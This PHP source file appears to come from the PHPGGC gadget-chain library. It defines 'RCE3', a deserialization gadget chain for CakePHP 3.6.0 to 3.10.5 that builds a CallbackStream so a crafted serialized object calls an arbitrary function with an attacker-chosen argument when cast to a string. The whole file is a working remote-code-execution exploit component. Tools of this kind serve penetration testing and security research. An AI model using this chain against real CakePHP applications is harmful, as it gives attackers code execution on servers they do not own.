<?php

namespace GadgetChain\CakePHP;

class RCE3 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '3.6.0 <= 3.10.5';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The parameter must not contain a backslash. The function receives a
    second argument, an empty array.';

    public function generate(array $parameters)
    {
        return new \Cake\Http\CallbackStream(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
